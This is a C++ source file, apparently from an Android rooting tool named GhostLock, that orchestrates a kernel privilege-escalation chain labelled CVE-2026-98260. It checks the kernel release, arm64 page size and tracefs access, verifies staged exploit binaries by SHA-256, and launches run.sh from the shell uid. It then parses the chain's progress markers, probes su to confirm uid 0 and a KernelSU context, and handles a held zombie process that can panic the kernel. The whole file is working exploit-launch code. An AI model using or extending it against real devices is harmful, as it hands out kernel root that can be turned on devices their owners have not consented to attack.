/*
 * GhostLock — cve_2026_98260 backend launcher.
 *
 * The verified CVE-2026-98260 chain (magicroot / libmagicroot.so / run.sh /
 * root_stage.sh plus the release's ko-syms table) is staged by the app in
 * <GHOSTLOCK_HOME>/cve98260/. This unit validates and prepares that tree,
 * launches run.sh with a private working directory and log, forwards its
 * output, and maps its DONE/FAIL markers to a StageResult. The exploit C chain
 * itself is not re-implemented here.
 *
 * Fail-fast preflight (all checks are read-only):
 *   release / arch / page size, the eight-file asset tree and its fixed
 *   SHA-256 table, directory writability, boot_id vs PARKED, the stock
 *   KernelSU manager's libksud.so, and tracefs. A failure emits one
 *   `[cve98260] issue=<code> detail=<...>` line and never forks.
 *
 * Progress: every run.sh/magicroot line is forwarded as `[cve98260] <line>`
 * and drives the monotonic phase tracker reported through support::run_state.
 * After DONE the temporary root is probed once and a single
 * `[verify] ... ok=true|false` line is emitted.
 *
 * run.sh backgrounds magicroot and polls its own log, so this launcher must
 * never force-reap the chain: a held stale timer zombie is intentional and
 * killing it can panic the kernel. The child is therefore left untouched on
 * timeout; only the log reader stops.
 */

#include "session/backend/cve_2026_98260_backend.hpp"

#include "kernelsnitch/utils.h"
#include "route/route_policy.hpp"
#include "support/native_resource.hpp"
#include "support/run_state.hpp"
#include "support/sha256.hpp"

#include <fcntl.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

#include <algorithm>
#include <cerrno>
#include <chrono>
#include <csignal>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <string_view>

extern char **environ;

namespace ghostlock::session::backend {
    namespace {
        using cve98260::AssetFingerprint;
        using cve98260::ChainPhase;
        using cve98260::FailureClass;
        using cve98260::PhaseStep;

        constexpr std::string_view kAssetDirectory = "cve98260";
        constexpr std::string_view kRunLogName = "cve98260-run.log";
        /* The app's run-state file knows this terminal step; the detailed
         * phase steps below are additional diagnostics reported through the
         * same contract. */
        constexpr const char *kBackendStep = "cve98260";
        constexpr const char *kBootIdPath = "/proc/sys/kernel/random/boot_id";
        constexpr const char *kTracefsRoot = "/sys/kernel/tracing";
        constexpr uint32_t kDefaultTimeoutMs = 300000;
        constexpr int32_t kShellUid = 2000;
        constexpr size_t kMaxPendingLine = 8192;
        constexpr size_t kMaxCommandOutput = 16384;
        constexpr uint32_t kManagerProbeTimeoutMs = 3000;
        constexpr uint32_t kVerifyTimeoutMs = 10000;
        constexpr uint32_t kManagerResetTimeoutMs = 5000;

        struct AssetPaths final {
            std::string root;
            std::string magicroot;
            std::string run_script;
            std::string root_script;
        };

        struct PreflightInfo final {
            std::string release;
            std::string symbols_name;
            std::string boot_id;
            std::string manager_package;
            std::string manager_lib;
        };

        struct RunOutcome final {
            bool done = false;
            bool fail = false;
            bool parked = false;
            std::string fail_reason;
        };

        struct CaptureResult final {
            bool spawned = false;
            bool exited = false;
            bool timed_out = false;
            int32_t status = 0;
            std::string output;
        };

        struct VerifyReport final {
            std::string uid = "unknown";
            std::string context = "unknown";
            std::string selinux = "unknown";
            bool module_live = false;
            bool manager_present = false;
            bool ksud_present = false;
            bool ok = false;
        };

        std::string join_path(const std::string &directory, std::string_view name) {
            std::string path = directory;
            if (!path.empty() && path.back() != '/') path.push_back('/');
            path.append(name.data(), name.size());
            return path;
        }

        bool path_is_regular_nonempty(const std::string &path) {
            struct stat info {};
            if (stat(path.c_str(), &info) != 0) return false;
            return S_ISREG(info.st_mode) != 0 && info.st_size > 0;
        }

        bool make_executable(const std::string &path) {
            struct stat info {};
            if (stat(path.c_str(), &info) != 0) return false;
            const mode_t mode =
                    static_cast<mode_t>(info.st_mode | S_IXUSR | S_IXGRP | S_IXOTH);
            return chmod(path.c_str(), mode) == 0;
        }

        bool read_text_file(const std::string &path, std::string *out) {
            std::FILE *file = std::fopen(path.c_str(), "r");
            if (file == nullptr) return false;
            out->clear();
            char buffer[256];
            while (out->size() < 4096U &&
                   std::fgets(buffer, static_cast<int>(sizeof(buffer)), file) != nullptr) {
                out->append(buffer);
            }
            std::fclose(file);
            while (!out->empty()) {
                const unsigned char last = static_cast<unsigned char>(out->back());
                if (last != ' ' && last != '\t' && last != '\r' && last != '\n') break;
                out->pop_back();
            }
            size_t first = 0;
            while (first < out->size()) {
                const unsigned char c = static_cast<unsigned char>((*out)[first]);
                if (c != ' ' && c != '\t' && c != '\r' && c != '\n') break;
                ++first;
            }
            if (first > 0) out->erase(0, first);
            return true;
        }

        std::string missing_asset_names(const std::string &root) {
            std::string missing;
            for (const AssetFingerprint &asset : cve98260::kAssets) {
                const std::string path =
                        join_path(root, std::string(asset.name));
                if (path_is_regular_nonempty(path)) continue;
                if (!missing.empty()) missing += ',';
                missing.append(asset.name.data(), asset.name.size());
            }
            return missing;
        }

        bool asset_tree_complete(const std::string &root) {
            return missing_asset_names(root).empty();
        }

        /* Verifies every entry against the fixed table shared with the app.
         * A size mismatch is reported before hashing so a truncated copy fails
         * without reading the file. */
        bool verify_assets(const std::string &root, std::string *detail) {
            for (const AssetFingerprint &asset : cve98260::kAssets) {
                const std::string path =
                        join_path(root, std::string(asset.name));
                struct stat info {};
                if (stat(path.c_str(), &info) != 0 || S_ISREG(info.st_mode) == 0) {
                    *detail = std::string(asset.name) + ": missing or not a regular file";
                    return false;
                }
                if (static_cast<uint64_t>(info.st_size) != asset.size) {
                    *detail = std::string(asset.name) + ": size=" +
                              std::to_string(static_cast<long long>(info.st_size)) +
                              " expected=" +
                              std::to_string(static_cast<long long>(asset.size));
                    return false;
                }
                std::string hex;
                if (!support::sha256_file_hex(path.c_str(), &hex)) {
                    *detail = std::string(asset.name) + ": unreadable";
                    return false;
                }
                if (std::string_view(hex) != asset.sha256) {
                    *detail = std::string(asset.name) + ": sha256=" + hex +
                              " expected=" + std::string(asset.sha256);
                    return false;
                }
            }
            return true;
        }

        bool directory_writable(const std::string &directory, std::string *detail) {
            if (access(directory.c_str(), W_OK | X_OK) != 0) {
                *detail = directory + ": " + std::strerror(errno);
                return false;
            }
            std::string probe = join_path(directory, ".glk98260-XXXXXX");
            const int32_t fd = mkstemp(probe.data());
            if (fd < 0) {
                *detail = directory + ": cannot create a file: " +
                          std::strerror(errno);
                return false;
            }
            (void) close(fd);
            (void) unlink(probe.c_str());
            return true;
        }

        bool environment_supported(const struct utsname &uts, std::string *detail) {
            const std::string machine = uts.machine;
            if (machine != "aarch64" && machine != "arm64") {
                *detail = "machine=" + machine + " (chain is arm64-only)";
                return false;
            }
            const long page = sysconf(_SC_PAGESIZE);
            if (page != 4096) {
                *detail = "page_size=" + std::to_string(static_cast<long long>(page)) +
                          " (chain assumes 4 KiB pages)";
                return false;
            }
            return true;
        }

        bool tracefs_usable(std::string *detail) {
            const std::string root = kTracefsRoot;
            struct stat info {};
            const std::string events = join_path(root, "events/kmem");
            if (stat(events.c_str(), &info) != 0 || S_ISDIR(info.st_mode) == 0) {
                *detail = events + ": missing";
                return false;
            }
            const std::string pipe = join_path(root, "per_cpu/cpu0/trace_pipe_raw");
            if (access(pipe.c_str(), R_OK) != 0) {
                *detail = pipe + ": " + std::strerror(errno);
                return false;
            }
            const std::string trigger =
                    join_path(root, "events/kmem/rss_stat/trigger");
            if (access(trigger.c_str(), W_OK) != 0) {
                *detail = trigger + ": " + std::strerror(errno);
                return false;
            }
            const std::string tracing_on = join_path(root, "tracing_on");
            if (access(tracing_on.c_str(), W_OK) != 0) {
                *detail = tracing_on + ": " + std::strerror(errno);
                return false;
            }
            return true;
        }

        void append_capped(std::string *out, const char *data, size_t size) {
            if (out->size() >= kMaxCommandOutput) return;
            const size_t room = kMaxCommandOutput - out->size();
            out->append(data, size < room ? size : room);
        }

        /* Bounded child capture used only for read-only preflight/verify
         * probes. Reaps exactly the probe child; it never touches the exploit
         * chain or a held zombie. */
        CaptureResult run_capture(const char *const *argv, bool use_path,
                                  uint32_t timeout_ms) {
            CaptureResult result;
            int32_t fds[2] = {-1, -1};
            if (pipe(fds) != 0) return result;
            const pid_t child = fork();
            if (child == 0) {
                (void) close(fds[0]);
                if (dup2(fds[1], STDOUT_FILENO) < 0) _exit(126);
                if (dup2(fds[1], STDERR_FILENO) < 0) _exit(126);
                if (fds[1] > STDERR_FILENO) (void) close(fds[1]);
                /* Never let a probe consume the app's status ACKs from the
                 * native process stdin. Do this after stdout/stderr are
                 * duplicated so fd 0 is free to be replaced. */
                const int32_t devnull = open("/dev/null", O_RDONLY | O_CLOEXEC);
                if (devnull >= 0) {
                    (void) dup2(devnull, STDIN_FILENO);
                    if (devnull > STDERR_FILENO) (void) close(devnull);
                }
                if (use_path) {
                    execvp(argv[0], const_cast<char *const *>(argv));
                } else {
                    execv(argv[0], const_cast<char *const *>(argv));
                }
                _exit(127);
            }
            (void) close(fds[1]);
            if (child < 0) {
                (void) close(fds[0]);
                return result;
            }
            result.spawned = true;
            const int32_t flags = fcntl(fds[0], F_GETFL, 0);
            if (flags >= 0) (void) fcntl(fds[0], F_SETFL, flags | O_NONBLOCK);

            const auto deadline = std::chrono::steady_clock::now() +
                                  std::chrono::milliseconds(timeout_ms);
            for (;;) {
                char buffer[1024];
                for (;;) {
                    const ssize_t count = read(fds[0], buffer, sizeof(buffer));
                    if (count > 0) {
                        append_capped(&result.output, buffer,
                                      static_cast<size_t>(count));
                        continue;
                    }
                    if (count < 0 && errno == EINTR) continue;
                    break;
                }
                const pid_t waited = waitpid(child, &result.status, WNOHANG);
                if (waited == child) {
                    result.exited = true;
                    break;
                }
                if (waited < 0 && errno != EINTR) break;
                if (std::chrono::steady_clock::now() >= deadline) {
                    result.timed_out = true;
                    (void) kill(child, SIGKILL);
                    (void) waitpid(child, &result.status, 0);
                    result.exited = true;
                    break;
                }
                usleep(20000);
            }
            /* The child may have exited while bytes were still in the pipe. */
            for (;;) {
                char buffer[1024];
                const ssize_t count = read(fds[0], buffer, sizeof(buffer));
                if (count > 0) {
                    append_capped(&result.output, buffer,
                                  static_cast<size_t>(count));
                    continue;
                }
                if (count < 0 && errno == EINTR) continue;
                break;
            }
            (void) close(fds[0]);
            return result;
        }

        bool capture_exit_zero(const CaptureResult &capture) {
            if (!capture.spawned || capture.timed_out || !capture.exited) return false;
            return WIFEXITED(capture.status) != 0 && WEXITSTATUS(capture.status) == 0;
        }

        std::string manager_lib_for_apk(std::string_view apk) {
            const size_t slash = apk.rfind('/');
            if (slash == std::string_view::npos) return {};
            const std::string directory(apk.substr(0, slash));
            const std::string candidates[] = {
                directory + "/lib/arm64/libksud.so",
                directory + "/lib/arm64-v8a/libksud.so",
            };
            for (const std::string &candidate : candidates) {
                if (access(candidate.c_str(), R_OK) == 0) return candidate;
            }
            return {};
        }

        /* Mirrors run.sh's manager loop: me.weishu.kernelsu first, then the
         * derivative packages run.sh also accepts. */
        bool probe_manager_lib(std::string *package, std::string *lib,
                               std::string *detail) {
            static constexpr const char *kManagers[] = {
                "me.weishu.kernelsu",
                "com.derq31.kernelsu",
                "com.king.kernelsu",
            };
            std::string failures;
            for (const char *candidate : kManagers) {
                const char *argv[] = {"/system/bin/pm", "path", candidate, nullptr};
                const CaptureResult capture =
                        run_capture(argv, false, kManagerProbeTimeoutMs);
                if (!capture_exit_zero(capture)) {
                    if (!failures.empty()) failures += ';';
                    failures += candidate;
                    failures += capture.timed_out ? ":timeout" : ":pm-failed";
                    continue;
                }
                const std::string apk =
                        cve98260::manager_apk_path(capture.output);
                const std::string found = manager_lib_for_apk(apk);
                if (!found.empty()) {
                    *package = candidate;
                    *lib = found;
                    return true;
                }
                if (!failures.empty()) failures += ';';
                failures += candidate;
                failures += ":no-libksud";
            }
            *detail = "no installed KernelSU manager lib/arm64/libksud.so (" +
                      failures + ")";
            return false;
        }

        bool module_live_from_proc() {
            std::FILE *file = std::fopen("/proc/modules", "r");
            if (file == nullptr) return false;
            char line[512];
            bool live = false;
            while (std::fgets(line, sizeof(line), file) != nullptr) {
                if (std::strncmp(line, "kernelsu ", 9) == 0) {
                    live = true;
                    break;
                }
            }
            std::fclose(file);
            return live;
        }

        std::string selinux_mode_from_sysfs() {
            std::string value;
            if (!read_text_file("/sys/fs/selinux/enforce", &value)) return "unknown";
            if (value == "1") return "enforcing";
            if (value == "0") return "permissive";
            return "unknown";
        }

        std::string sanitize_field(std::string_view value) {
            std::string out(value);
            for (char &c : out) {
                if (c == ' ' || c == '\t' || c == '\r' || c == '\n') c = '_';
            }
            return out;
        }

        std::string field_after(std::string_view output, std::string_view key) {
            const size_t position = output.find(key);
            if (position == std::string_view::npos) return {};
            const size_t start = position + key.size();
            const size_t end = output.find_first_of(" \t\r\n", start);
            return std::string(
                    output.substr(start, end == std::string_view::npos
                                                 ? std::string_view::npos
                                                 : end - start));
        }

        /* One su probe after DONE. The preflight already proved the manager
         * and ksud are readable; this confirms the temporary root actually
         * landed. The probe child is reaped normally and is unrelated to the
         * chain's held zombies. */
        VerifyReport verify_temporary_root(const PreflightInfo &info) {
            VerifyReport report;
            report.manager_present = !info.manager_lib.empty();
            static constexpr const char *kVerifyScript =
                    "id; "
                    "if [ -x /data/adb/ksud ]; then echo ksud=present; "
                    "else echo ksud=missing; fi; "
                    "if grep -q '^kernelsu ' /proc/modules; then echo module=live; "
                    "else echo module=missing; fi; "
                    "getenforce 2>/dev/null";
            struct Candidate final {
                const char *path;
                bool use_path;
            };
            static constexpr Candidate kCandidates[] = {
                {"su", true},
                {"/data/adb/ksu/bin/su", false},
            };
            std::string output;
            for (const Candidate &candidate : kCandidates) {
                const char *argv[] = {candidate.path, "-c", kVerifyScript, nullptr};
                const CaptureResult capture =
                        run_capture(argv, candidate.use_path, kVerifyTimeoutMs);
                /* A denied system su prints an error but runs no marker; only
                 * accept output that came from the script itself. */
                const bool ran_script =
                        capture.output.find("uid=") != std::string::npos ||
                        capture.output.find("ksud=") != std::string::npos ||
                        capture.output.find("module=") != std::string::npos;
                if (capture.spawned && ran_script) {
                    output = capture.output;
                    break;
                }
            }
            if (output.find("uid=0(") != std::string::npos ||
                output.find("uid=0 ") != std::string::npos) {
                report.uid = "0";
            } else if (!output.empty()) {
                report.uid = "nonzero";
            }
            const std::string context = field_after(output, "context=");
            if (!context.empty()) report.context = context;
            if (output.find("ksud=present") != std::string::npos) {
                report.ksud_present = true;
            } else if (output.empty()) {
                report.ksud_present = access("/data/adb/ksud", X_OK) == 0;
            }
            if (output.find("module=live") != std::string::npos) {
                report.module_live = true;
            } else {
                report.module_live = module_live_from_proc();
            }
            if (output.find("Enforcing") != std::string::npos) {
                report.selinux = "enforcing";
            } else if (output.find("Permissive") != std::string::npos) {
                report.selinux = "permissive";
            } else {
                report.selinux = selinux_mode_from_sysfs();
            }
            report.ok = report.uid == "0" &&
                        report.context.starts_with("u:r:ksu:s0") &&
                        report.module_live && report.ksud_present &&
                        report.manager_present;
            return report;
        }

        void emit_verify_line(const VerifyReport &report) {
            const char *ok = report.ok ? "true" : "false";
            std::fprintf(stdout,
                         "[verify] uid=%s context=%s selinux=%s module=%s "
                         "manager=%s ksud=%s ok=%s\n",
                         sanitize_field(report.uid).c_str(),
                         sanitize_field(report.context).c_str(),
                         sanitize_field(report.selinux).c_str(),
                         report.module_live ? "live" : "missing",
                         report.manager_present ? "present" : "missing",
                         report.ksud_present ? "present" : "missing", ok);
            std::fflush(stdout);
        }

        /* KernelSU's manager creates its root Shell once per process
         * (`KernelSUApplication.onCreate`). A manager process that started
         * before the module was late-loaded keeps the cached non-root Shell,
         * so `SuperUserRepositoryImpl.getAppList()` returns "Root access is
         * required" even though su itself works. The official late-load flow
         * restarts the manager for exactly this reason; force-stopping is
         * enough, the next launch is a fresh process that installs the
         * `[ksu_driver]` fd at setresuid and recreates the shell. Best-effort:
         * the root chain is already verified, so a failed stop must not turn
         * a successful run into a failure. */
        bool reset_su_manager(const PreflightInfo &info) {
            if (info.manager_package.empty()) return false;
            const char *argv[] = {"/system/bin/am", "force-stop",
                                  info.manager_package.c_str(), nullptr};
            const CaptureResult capture =
                    run_capture(argv, false, kManagerResetTimeoutMs);
            if (capture_exit_zero(capture)) {
                pr_info("cve98260: force-stopped %s so its next launch "
                        "recreates the root shell\n",
                        info.manager_package.c_str());
                return true;
            }
            pr_warning("cve98260: am force-stop %s failed (best-effort); open "
                       "the manager manually if its app list stays empty\n",
                       info.manager_package.c_str());
            return false;
        }

        void emit_issue_line(FailureClass failure, std::string_view detail) {
            std::fprintf(stdout, "[cve98260] issue=%s detail=%.*s\n",
                         cve98260::failure_class_token(failure),
                         static_cast<int>(detail.size()), detail.data());
            std::fflush(stdout);
        }

        FailureClass preflight(const std::string &home, AssetPaths *paths,
                               PreflightInfo *info, std::string *detail) {
            struct utsname uts {};
            if (uname(&uts) != 0) {
                *detail = "uname failed";
                return FailureClass::UnsupportedEnvironment;
            }
            info->release = uts.release;
            if (!cve98260::release_supported(info->release)) {
                *detail = "release=" + info->release +
                          " (the pinned bundle ships only 6.12.58 symbols)";
                return FailureClass::UnsupportedKernel;
            }
            info->symbols_name =
                    std::string(cve98260::symbols_file_name(info->release));
            if (!environment_supported(uts, detail)) {
                return FailureClass::UnsupportedEnvironment;
            }

            const std::string nested = join_path(home, std::string(kAssetDirectory));
            if (asset_tree_complete(nested)) {
                paths->root = nested;
            } else if (asset_tree_complete(home)) {
                pr_warning("cve98260: assets found directly in GHOSTLOCK_HOME=%s; "
                           "the app contract is <home>/cve98260/\n",
                           home.c_str());
                paths->root = home;
            } else {
                *detail = "incomplete asset tree under " + nested +
                          " (missing or empty: " + missing_asset_names(nested) +
                          ")";
                return FailureClass::AssetTreeMissing;
            }
            if (access(paths->root.c_str(), W_OK | X_OK) != 0) {
                *detail = paths->root + ": " + std::strerror(errno);
                return FailureClass::TargetNotWritable;
            }
            if (!verify_assets(paths->root, detail)) {
                return FailureClass::AssetHashMismatch;
            }
            if (!directory_writable(paths->root, detail)) {
                return FailureClass::TargetNotWritable;
            }

            if (!read_text_file(kBootIdPath, &info->boot_id)) {
                info->boot_id = "unknown";
            }
            std::string parked;
            const bool have_parked =
                    read_text_file(join_path(paths->root, "PARKED"), &parked);
            if (cve98260::parked_same_boot(info->boot_id, parked)) {
                *detail = "PARKED=" + parked + " boot_id=" + info->boot_id +
                          " (same-boot held zombie; reboot required)";
                return FailureClass::ParkedZombie;
            }
            if (have_parked) {
                pr_info("cve98260: stale PARKED marker from an earlier boot; "
                        "run.sh will replace it\n");
            }

            if (!probe_manager_lib(&info->manager_package, &info->manager_lib,
                                   detail)) {
                return FailureClass::NoSuManager;
            }
            if (!tracefs_usable(detail)) {
                return FailureClass::TracefsUnavailable;
            }

            paths->magicroot = join_path(paths->root, "magicroot");
            paths->run_script = join_path(paths->root, "run.sh");
            paths->root_script = join_path(paths->root, "root_stage.sh");
            return FailureClass::None;
        }

        void write_all(int32_t fd, const char *data, size_t size) {
            while (size > 0) {
                const ssize_t written = write(fd, data, size);
                if (written > 0) {
                    data += written;
                    size -= static_cast<size_t>(written);
                    continue;
                }
                if (written < 0 && errno == EINTR) continue;
                return;
            }
        }

        void forward_line(std::string_view line) {
            std::fprintf(stdout, "[cve98260] %.*s\n",
                         static_cast<int>(line.size()), line.data());
            std::fflush(stdout);
        }

        void consume_line(std::string_view line, RunOutcome &outcome,
                          cve98260::PhaseTracker &phases) {
            std::string_view marker = line;
            if (!marker.empty() && marker.back() == '\r') marker.remove_suffix(1);
            if (!marker.empty()) forward_line(marker);
            if (marker == "DONE") {
                outcome.done = true;
            } else if (marker == "PARKED=1") {
                outcome.parked = true;
            } else if (marker.starts_with("FAIL=")) {
                outcome.fail = true;
                outcome.fail_reason.assign(marker);
            }
            PhaseStep step;
            if (phases.observe(marker, &step)) {
                if (step.completed != ChainPhase::None) {
                    support::run_state::complete(
                        cve98260::chain_phase_token(step.completed));
                }
                if (step.started != ChainPhase::None) {
                    support::run_state::enter(
                        cve98260::chain_phase_token(step.started));
                }
            }
        }

        void consume_chunk(std::string_view chunk, std::string &pending,
                           RunOutcome &outcome,
                           cve98260::PhaseTracker &phases) {
            pending.append(chunk.data(), chunk.size());
            size_t start = 0;
            for (;;) {
                const size_t newline = pending.find('\n', start);
                if (newline == std::string::npos) break;
                consume_line(
                    std::string_view(pending).substr(start, newline - start),
                    outcome, phases);
                start = newline + 1;
            }
            if (start > 0) pending.erase(0, start);
            if (pending.size() > kMaxPendingLine) {
                consume_line(pending, outcome, phases);
                pending.clear();
            }
        }

        /* A regular file that keeps growing: read returns 0 at the current
         * EOF and later bytes are picked up by the next read. */
        void drain_log(int32_t fd, std::string &pending, RunOutcome &outcome,
                       cve98260::PhaseTracker &phases) {
            char buffer[4096];
            for (;;) {
                const ssize_t count = read(fd, buffer, sizeof(buffer));
                if (count > 0) {
                    consume_chunk(
                        std::string_view(buffer, static_cast<size_t>(count)),
                        pending, outcome, phases);
                    continue;
                }
                if (count < 0 && errno == EINTR) continue;
                return;
            }
        }

        int32_t exit_code_of(int32_t status) {
            if (WIFEXITED(status)) return WEXITSTATUS(status);
            if (WIFSIGNALED(status)) return 128 + WTERMSIG(status);
            return -1;
        }

        void enter_verify_phase(cve98260::PhaseTracker &phases) {
            if (phases.current() == ChainPhase::Verify) return;
            PhaseStep step;
            if (!phases.advance(ChainPhase::Verify, &step)) return;
            if (step.completed != ChainPhase::None) {
                support::run_state::complete(
                    cve98260::chain_phase_token(step.completed));
            }
            support::run_state::enter(cve98260::chain_phase_token(ChainPhase::Verify));
        }
    } // namespace

    template <class Middleware>
        requires(Middleware::kind == profile::RouteKind::Direct98260)
    StageResult Cve2026_98260Policy::run(ExploitSession &session,
                                         const profile::kernel_offsets &decoded,
                                         const char *debug_dir, bool force_attack,
                                         VictimChain &chain) {
        (void) chain;
        if (session.runtime.init() != 0) {
            pr_warning("cve98260: runtime configuration failed errno=%d\n", errno);
            return StageResult::Failed;
        }
        if (debug_dir && debug_dir[0])
            session.runtime.debug_dir = debug_dir;

        const std::string home = session.runtime.home_dir;
        const uid_t uid = getuid();
        if (uid != 0 && uid != static_cast<uid_t>(kShellUid) && !force_attack) {
            pr_warning("cve98260: uid=%d is neither root nor shell(%d); the "
                       "tracefs chain needs the shell domain (Shizuku), rerun "
                       "with --force-attack only if the environment is known\n",
                       static_cast<int>(uid), static_cast<int>(kShellUid));
            emit_issue_line(FailureClass::Precheck,
                            "uid is neither root nor shell");
            return StageResult::Failed;
        }

        AssetPaths paths{};
        PreflightInfo info{};
        std::string detail;
        const FailureClass failure = preflight(home, &paths, &info, &detail);
        if (failure != FailureClass::None) {
            pr_warning("cve98260: preflight failed class=%s detail=%s\n",
                       cve98260::failure_class_token(failure), detail.c_str());
            emit_issue_line(failure, detail);
            return StageResult::Failed;
        }

        if (!make_executable(paths.magicroot)) {
            detail = paths.magicroot + ": " + std::strerror(errno);
            pr_warning("cve98260: preflight failed class=missing_launcher "
                       "detail=%s\n",
                       detail.c_str());
            emit_issue_line(FailureClass::MissingLauncher, detail);
            return StageResult::Failed;
        }
        (void) make_executable(paths.run_script);
        (void) make_executable(paths.root_script);

        uint32_t timeout_ms = decoded.execution.race_route_done_timeout_ms;
        if (timeout_ms == 0) timeout_ms = kDefaultTimeoutMs;
        const uint32_t poll_ms =
                cve98260::log_poll_interval_ms(decoded.execution);

        const std::string log_path = join_path(home, kRunLogName);
        support::UniqueFd log_fd(open(log_path.c_str(),
                                      O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600));
        if (!log_fd.valid()) {
            detail = log_path + ": " + std::strerror(errno);
            pr_warning("cve98260: cannot create run log class=workdir detail=%s\n",
                       detail.c_str());
            emit_issue_line(FailureClass::TargetNotWritable, detail);
            return StageResult::Failed;
        }
        char header[2048];
        const int32_t header_length = std::snprintf(
            header, sizeof(header),
            "[cve98260] home=%s root=%s uid=%d kernel=%s assets=%s "
            "manager=%s boot_id=%s timeout_ms=%u poll_ms=%u\n",
            home.c_str(), paths.root.c_str(), static_cast<int>(uid),
            info.release.c_str(), info.symbols_name.c_str(),
            info.manager_package.c_str(), info.boot_id.c_str(), timeout_ms,
            poll_ms);
        if (header_length > 0) {
            const size_t length = std::min(static_cast<size_t>(header_length),
                                           sizeof(header) - 1);
            write_all(log_fd.get(), header, length);
        }
        support::UniqueFd read_fd(open(log_path.c_str(), O_RDONLY | O_CLOEXEC));
        if (!read_fd.valid()) {
            detail = log_path + ": " + std::strerror(errno);
            pr_warning("cve98260: cannot reopen run log class=workdir detail=%s\n",
                       detail.c_str());
            emit_issue_line(FailureClass::TargetNotWritable, detail);
            return StageResult::Failed;
        }

        pr_info("cve98260: uid=%d kernel=%s assets=%s manager=%s boot_id=%s "
                "timeout_ms=%u poll_ms=%u\n",
                static_cast<int>(uid), info.release.c_str(), paths.root.c_str(),
                info.manager_package.c_str(), info.boot_id.c_str(), timeout_ms,
                poll_ms);

        char sh_name[] = "sh";
        char *const argv[] = {sh_name, paths.run_script.data(), nullptr};
        const pid_t child = fork();
        if (child == 0) {
            /* async-signal-safe operations only until execve */
            if (chdir(paths.root.c_str()) != 0) _exit(126);
            if (dup2(log_fd.get(), STDOUT_FILENO) < 0) _exit(126);
            if (dup2(log_fd.get(), STDERR_FILENO) < 0) _exit(126);
            if (log_fd.get() > STDERR_FILENO) (void) close(log_fd.get());
            if (read_fd.get() > STDERR_FILENO) (void) close(read_fd.get());
            /* The chain never reads stdin; detach it so a child su cannot
             * consume the app's status ACKs. */
            const int32_t devnull = open("/dev/null", O_RDONLY | O_CLOEXEC);
            if (devnull >= 0) {
                (void) dup2(devnull, STDIN_FILENO);
                if (devnull > STDERR_FILENO) (void) close(devnull);
            }
            execve("/system/bin/sh", argv, environ);
            _exit(127);
        }
        log_fd.reset();
        if (child < 0) {
            detail = std::string("fork failed: ") + std::strerror(errno);
            pr_warning("cve98260: %s\n", detail.c_str());
            emit_issue_line(FailureClass::Unknown, detail);
            return StageResult::Failed;
        }

        support::run_state::enter(kBackendStep);
        support::run_state::enter(cve98260::chain_phase_token(ChainPhase::Preflight));

        const auto started = std::chrono::steady_clock::now();
        const auto timeout = std::chrono::milliseconds(static_cast<int64_t>(timeout_ms));
        bool reaped = false;
        bool wait_failed = false;
        bool timed_out = false;
        int32_t status = 0;
        RunOutcome outcome{};
        cve98260::PhaseTracker phases{};
        std::string pending;

        for (;;) {
            drain_log(read_fd.get(), pending, outcome, phases);
            if (!reaped) {
                const pid_t waited = waitpid(child, &status, WNOHANG);
                if (waited == child) {
                    reaped = true;
                } else if (waited < 0 && errno != EINTR) {
                    reaped = true;
                    wait_failed = true;
                }
            }
            if (reaped) {
                drain_log(read_fd.get(), pending, outcome, phases);
                break;
            }
            if (std::chrono::steady_clock::now() - started >= timeout) {
                timed_out = true;
                break;
            }
            usleep(static_cast<useconds_t>(poll_ms) * 1000U);
        }
        if (!pending.empty()) consume_line(pending, outcome, phases);

        if (timed_out) {
            pr_warning("cve98260: run.sh did not finish within %u ms; leaving the "
                       "chain running (a held stale-timer zombie must not be "
                       "reaped) class=timeout\n",
                       timeout_ms);
            emit_issue_line(FailureClass::Timeout, "run.sh");
            return StageResult::Failed;
        }
        if (wait_failed) {
            pr_warning("cve98260: waitpid failed errno=%d class=unknown\n", errno);
            emit_issue_line(FailureClass::Unknown, "waitpid failed");
            return StageResult::Failed;
        }

        const int32_t exit_code = exit_code_of(status);
        pr_info("cve98260: run.sh exit=%d done=%d parked=%d fail=%d\n", exit_code,
                outcome.done ? 1 : 0, outcome.parked ? 1 : 0, outcome.fail ? 1 : 0);
        if (outcome.done && !outcome.fail && exit_code == 0) {
            if (outcome.parked) {
                pr_warning("cve98260: PARKED=1; this boot holds a stale-timer "
                           "zombie (do not reap it, reboot before the next run)\n");
            }
            enter_verify_phase(phases);
            const VerifyReport verify = verify_temporary_root(info);
            emit_verify_line(verify);
            if (!verify.ok) {
                const std::string verify_detail =
                        "uid=" + verify.uid + " context=" + verify.context +
                        " module=" + (verify.module_live ? "live" : "missing") +
                        " ksud=" + (verify.ksud_present ? "present" : "missing");
                pr_warning("cve98260: post-DONE verification failed class=%s "
                           "detail=%s\n",
                           cve98260::failure_class_token(
                                   FailureClass::VerifyFailed),
                           verify_detail.c_str());
                emit_issue_line(FailureClass::VerifyFailed, verify_detail);
                return StageResult::Failed;
            }
            /* Root is verified: evict the manager's stale non-root shell
             * before the user opens it. Non-fatal, the root chain stands. */
            (void) reset_su_manager(info);
            support::run_state::complete(
                cve98260::chain_phase_token(ChainPhase::Verify));
            support::run_state::complete(kBackendStep);
            pr_info("cve98260: KernelSU chain reported DONE and verified%s\n",
                    outcome.parked ? " (parked zombie held)" : "");
            return StageResult::Continue;
        }

        FailureClass failure_class = FailureClass::UnexpectedExit;
        if (outcome.parked && !outcome.done) {
            /* run.sh only parks after a held zombie; that is the state the next
             * launch must see as parked_zombie, regardless of the FAIL marker. */
            failure_class = FailureClass::ParkedZombie;
        } else if (outcome.fail) {
            failure_class = cve98260::classify_failure_line(outcome.fail_reason);
        }
        pr_warning("cve98260: failure class=%s exit=%d done=%d parked=%d "
                   "reason=%s\n",
                   cve98260::failure_class_token(failure_class), exit_code,
                   outcome.done ? 1 : 0, outcome.parked ? 1 : 0,
                   outcome.fail ? outcome.fail_reason.c_str() : "none");
        if (!outcome.fail || failure_class == FailureClass::Unknown) {
            emit_issue_line(failure_class,
                            outcome.fail_reason.empty()
                                    ? "run.sh ended without DONE"
                                    : outcome.fail_reason);
        }
        return StageResult::Failed;
    }

    /* Explicit instantiation: the only catalogued route for this backend. */
    template StageResult Cve2026_98260Policy::run<route::Direct98260Policy>(
        ExploitSession &, const profile::kernel_offsets &, const char *, bool,
        VictimChain &);
} // namespace ghostlock::session::backend
